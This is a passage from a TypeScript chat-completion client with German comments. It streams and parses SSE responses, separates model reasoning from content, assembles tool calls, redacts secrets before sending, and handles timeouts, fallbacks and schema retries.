      ({ ok: false, kind, detail, partial: backContent(content), reasoning: back(reasoning), ...extra, ...(usage ? { usage } : {}), timing: timing(), redactions });

    if (req.signal?.aborted) return fail("aborted", "aborted before start");

    const body: Record<string, unknown> = {};
    for (const [k, v] of Object.entries(req.params ?? {})) if (!RESERVED.has(k)) body[k] = v;
    body.model = req.model;
    // Ein halbes Zeichenpaar (in der Mitte eines Emojis gekürzter Text) beantwortet ein strenger Server mit HTTP 400 — es geht als U+FFFD hinaus.
    body.messages = wellFormedDeep(req.messages);
    body.stream = stream;
    if (req.tools && req.tools.length > 0) body.tools = wellFormedDeep(req.tools);
    if (rs) {
      body.response_format = { type: "json_schema", json_schema: { name: rs.name ?? "response", schema: sentSchema, ...(rs.strict !== undefined ? { strict: rs.strict } : {}) } };
    }
    if (stream && (req.includeUsage ?? opts.includeUsage) === true) {
      body.stream_options = { ...(isRecord(body.stream_options) ? body.stream_options : {}), include_usage: true };
    }
    const url = `${normalizeEndpoint(req.endpoint.url)}/v1/chat/completions`;
    // Der Schlüssel geht nur über https, an diese Maschine oder mit der Freigabe des Endpunkts (`allowInsecureHttp`); sonst keine Anfrage.
    let headers: Record<string, string>;
    try {
      headers = authHeaders(req.endpoint.apiKey, { url: req.endpoint.url, allowInsecureHttp: req.endpoint.allowInsecureHttp });
    } catch (e) {
      if (!(e instanceof EndpointInsecureError)) throw e;
      return fail("network", "the key of this endpoint is not sent unencrypted; allow it in the settings of this endpoint");
    }

    const ctrl = new AbortController();
    const onCallerAbort = (): void => ctrl.abort();
    req.signal?.addEventListener("abort", onCallerAbort, { once: true });

    let timedOutAfter: number | null = null;
    let waitMs = stream ? firstMs : nonStreamMs;
    const fire = (): void => { timedOutAfter = waitMs; ctrl.abort(); };
    let timer = clock.setTimeout(fire, waitMs);
    const rearm = (ms: number): void => {
      waitMs = ms;
      clock.clearTimeout(timer);
      timer = clock.setTimeout(fire, ms);
    };

    // Der Denkkanal hängt am Modell, und das nennt der Server erst im ersten Chunk: der Splitter entsteht beim ersten Text.
    let splitterMade: ThinkSplitter | null = null;
    const splitter = (): ThinkSplitter =>
      splitterMade ??= new ThinkSplitter({ channel: req.thinkChannel ?? (familyFromName(req.model) === "gemma4" || familyFromName(model ?? "") === "gemma4") });
    const assembler = new ToolCallAssembler();
    const heads = new Set<number>();
    let sawToolCall = false;
    let sawSse = false;
    let finishReason: string | undefined;
    let model: string | undefined;
    let rest = "";
    let raw = "";

    // Stream-Token laufen durch einen Restaurierer (ein Platzhalter kann über Chunks verteilt sein);
    // `content`/`reasoning` bleiben der Rohstrom und werden erst am Ende restauriert.
    let contentBack = session?.restorer();
    const reasoningBack = session?.restorer();
    // gpt-oss streut geschützte Bindestriche und schmale Leerzeichen ein; ersetzt wird je Chunk, vor der Rückwandlung der Platzhalter (der eigene Text bleibt unberührt).
    const normalize = req.normalizeChars ?? req.restoreContent !== "json";
    const emitContent = (fromModel: string): void => { const c = normalize ? normalizeModelChars(fromModel) : fromModel; if (c !== "") { content += c; const o = contentBack ? contentBack.push(c) : c; if (o !== "") req.onToken?.(o); } };
    const emitReasoning = (r: string): void => { if (r !== "") { reasoning += r; const o = reasoningBack ? reasoningBack.push(r) : r; if (o !== "") req.onReasoning?.(o); } };
    const emit = (s: ThinkSplitResult): void => {
      if (s.resetContent) {
        // Der Text bis hierher war das Denken (`reasoning` dieses Zugs trägt ihn): Rohstrom, Rückwandler und Anzeige beginnen neu.
        emitReasoning(s.reasoning);
        content = "";
        contentBack = session?.restorer();
        req.onContentReset?.();
        emitContent(s.content);
        return;
      }
      emitContent(s.content);
      emitReasoning(s.reasoning);
    };
    const drainSplitter = (): void => {
      const tail = splitterMade?.flush();
      if (tail) emit(tail);
      const c = contentBack?.flush() ?? "";
      if (c !== "") req.onToken?.(c);
      const r = reasoningBack?.flush() ?? "";
      if (r !== "") req.onReasoning?.(r);
    };
    const digest = (text: string): void => {
      const p = parseSSE(text);
      const complete = text.slice(0, text.length - p.rest.length);
      rest = p.rest;
      if (!sawSse && /^\s*data:/m.test(complete)) sawSse = true;
      if (model === undefined && p.model) model = p.model;
      if (finishReason === undefined && p.finishReason) finishReason = p.finishReason;
      if (p.usage) usage = { ...usage, ...p.usage };
      for (const r of p.reasoning) emitReasoning(r);
      for (const c of p.content) emit(splitter().push(c));
      for (const d of p.toolCalls) {
        assembler.push(d);
        sawToolCall = true;
        if (d.name !== undefined && !heads.has(d.index)) {
          heads.add(d.index);
          req.onToolCallHead?.(d.name);
        }
      }
    };
    const onChunk = (chunk: string): void => {
      firstChunkAt ??= clock.now();
      raw += chunk;
      if (stream) digest(rest + chunk);
      if (stream) rearm(sawToolCall ? toolMs : idleMs);
    };

    let status: number;
    try {
      status = await transport.postStream(url, body, headers, onChunk, ctrl.signal);
    } catch (e) {
      drainSplitter();
      if (namedErrorName(e) === "AbortError") {
        return timedOutAfter !== null
          ? fail("timeout", `no data for ${timedOutAfter / 1000}s`, { timeoutSeconds: timedOutAfter / 1000 })
          : fail("aborted", "aborted");
      }
      if (namedErrorName(e) === "StreamNetworkError" && transport !== opts.fallbackTransport && opts.fallbackTransport && mayFallBack(stream) && raw === "") {
        cleanup();
        // Der erste Weg gilt erst als abgelehnt, wenn der Fallback GELINGT: ein kurz abwesender Server (Verbindung
        // verweigert) darf den Client nicht dauerhaft auf Nicht-Stream stellen.
        const viaFallback = await run(req, opts.fallbackTransport, false, session);
        if (viaFallback.ok && stream) streamRefused = true;
        return viaFallback;
      }
      return fail("network", e instanceof Error ? e.message : "network error");
    } finally {
      cleanup();
    }

    function cleanup(): void {
      clock.clearTimeout(timer);
      req.signal?.removeEventListener("abort", onCallerAbort);
    }

    // Eine letzte data-Zeile ohne abschließenden Zeilenumbruch liegt noch in `rest`.
    if (stream && rest.trim() !== "") digest(`${rest}\n`);
    drainSplitter();

    if (status < 200 || status >= 300) {
      // Der Fehlerkörper steht in der LETZTEN Zeile, wenn vorher Strom kam: Anthropic meldet `overloaded_error` und Co. als
      // Ereignis mitten im Strom, der Transport hängt es als JSON-Zeile an (Welle 23).
      const lastLine = raw.trimEnd().split(/\r\n|\n|\r/).at(-1) ?? "";
      const detail = errorMessageFromText(raw) ?? (lastLine !== raw.trim() ? errorMessageFromText(lastLine) : null) ?? (oneLine(raw) || `HTTP ${status}`);
      const overflow = OVERFLOW_RE.test(raw);
      // Ein Server ohne `json_schema` lehnt die ganze Anfrage ab: einmal ohne. Die Wiederholung trägt kein Schema mehr, kann also nicht erneut hierher.
      if (status === 400 && rs && !overflow) {
        const { response_format: _rejected, ...params } = req.params ?? {};
        const again = await run({ ...req, params, responseSchema: undefined }, transport, stream, session);
        return { ...again, retriedWithoutSchema: true, timing: { ...again.timing, startedAt } };
      }
      return fail(overflow ? "overflow" : "http", detail, { status, body: raw.slice(0, ERROR_BODY_CAP) });
    }

    let streamed = true;
    let toolCalls: ToolCall[];
    if (!sawSse && raw.trim() !== "") {
      const done = readCompletion(raw);
      if (done === null) {
        const envelope = errorMessageFromText(raw, { bodyMayBeSuccess: true });
        const detail = envelope ?? oneLine(raw);
        return fail(OVERFLOW_RE.test(raw) ? "overflow" : "http", detail, { status, body: raw.slice(0, ERROR_BODY_CAP) });
      }
      streamed = false;
      usage = done.usage;
      model = done.model; // vor dem Splitter: der Denkkanal richtet sich nach dem Modell, das der Server nennt
      emit(splitter().push(done.content));
      emitReasoning(done.reasoning);
      drainSplitter();
      toolCalls = done.toolCalls;
      finishReason = done.finishReason;
    } else {
      toolCalls = assembler.finish();
    }

    // Abgeschnitten OHNE Text (bei Reasoning-Modellen der Normalfall: das Denken verbraucht das
    // Budget) ist ein Fehler, keine leere Erfolgsmeldung — REGISTRY „Abgeschnittene LLM-Antwort".
    if (isTruncated(finishReason) && content === "") return fail("truncated", "finish_reason: length, no text");

    return {
      ok: true,
      content: backContent(content),
      reasoning: back(reasoning),
      toolCalls: session ? toolCalls.map((t) => ({ ...t, arguments: restoreInJson(session, t.arguments) })) : toolCalls,
      ...(finishReason !== undefined ? { finishReason } : {}),
      ...(model !== undefined ? { model } : {}),
      truncated: isTruncated(finishReason),
      streamed,
      ...(usage ? { usage } : {}),
      timing: timing(),
      redactions,
    };
  }

  /** Die Gesamtfrist sitzt außen um den ganzen Aufruf: sie bricht über das Signal ab, das `run` (samt Fallback) ohnehin beachtet, und benennt danach nur das
   *  `aborted` um, das sie selbst ausgelöst hat. Ein Abbruch des Aufrufers, der früher kommt, bleibt `aborted`. */
  async function withDeadline(req: ChatRequest, ms: number, send: (r: ChatRequest) => Promise<ChatResult>): Promise<DeadlineChatResult> {
    const ctrl = new AbortController();
    let expired = false;
    const onCallerAbort = (): void => ctrl.abort();
    if (req.signal?.aborted) ctrl.abort(); else req.signal?.addEventListener("abort", onCallerAbort, { once: true });
    const timer = clock.setTimeout(() => { if (!ctrl.signal.aborted) { expired = true; ctrl.abort(); } }, ms);
    try {
      const res = await send({ ...req, signal: ctrl.signal });
      return expired && !res.ok && res.kind === "aborted" ? { ...res, kind: "deadline", detail: `no result within ${ms / 1000}s`, timeoutSeconds: ms / 1000 } : res;
    } finally {
      clock.clearTimeout(timer);
      req.signal?.removeEventListener("abort", onCallerAbort);
    }
  }

  return {
    complete(req: ChatRequest): Promise<DeadlineChatResult> {
      const stream = req.stream ?? true;
      // EINE Session je Aufruf: sie schwärzt eine Kopie, der Fallback und die Rückwandlung teilen sie.
      const session = opts.redact === false ? null : createRedactionSession(opts.redact?.rules ?? DEFAULT_REDACT_RULES);
      const wire: ChatRequest = session ? { ...req, messages: redactWith(req.messages, session) } : req;
      const send = (r: ChatRequest): Promise<ChatResult> =>
        streamRefused && opts.fallbackTransport && mayFallBack(stream) ? run(r, opts.fallbackTransport, false, session) : run(r, opts.transport, stream, session);
      return opts.totalTimeoutMs === undefined ? send(wire) : withDeadline(wire, opts.totalTimeoutMs, send);
    },
  };
}
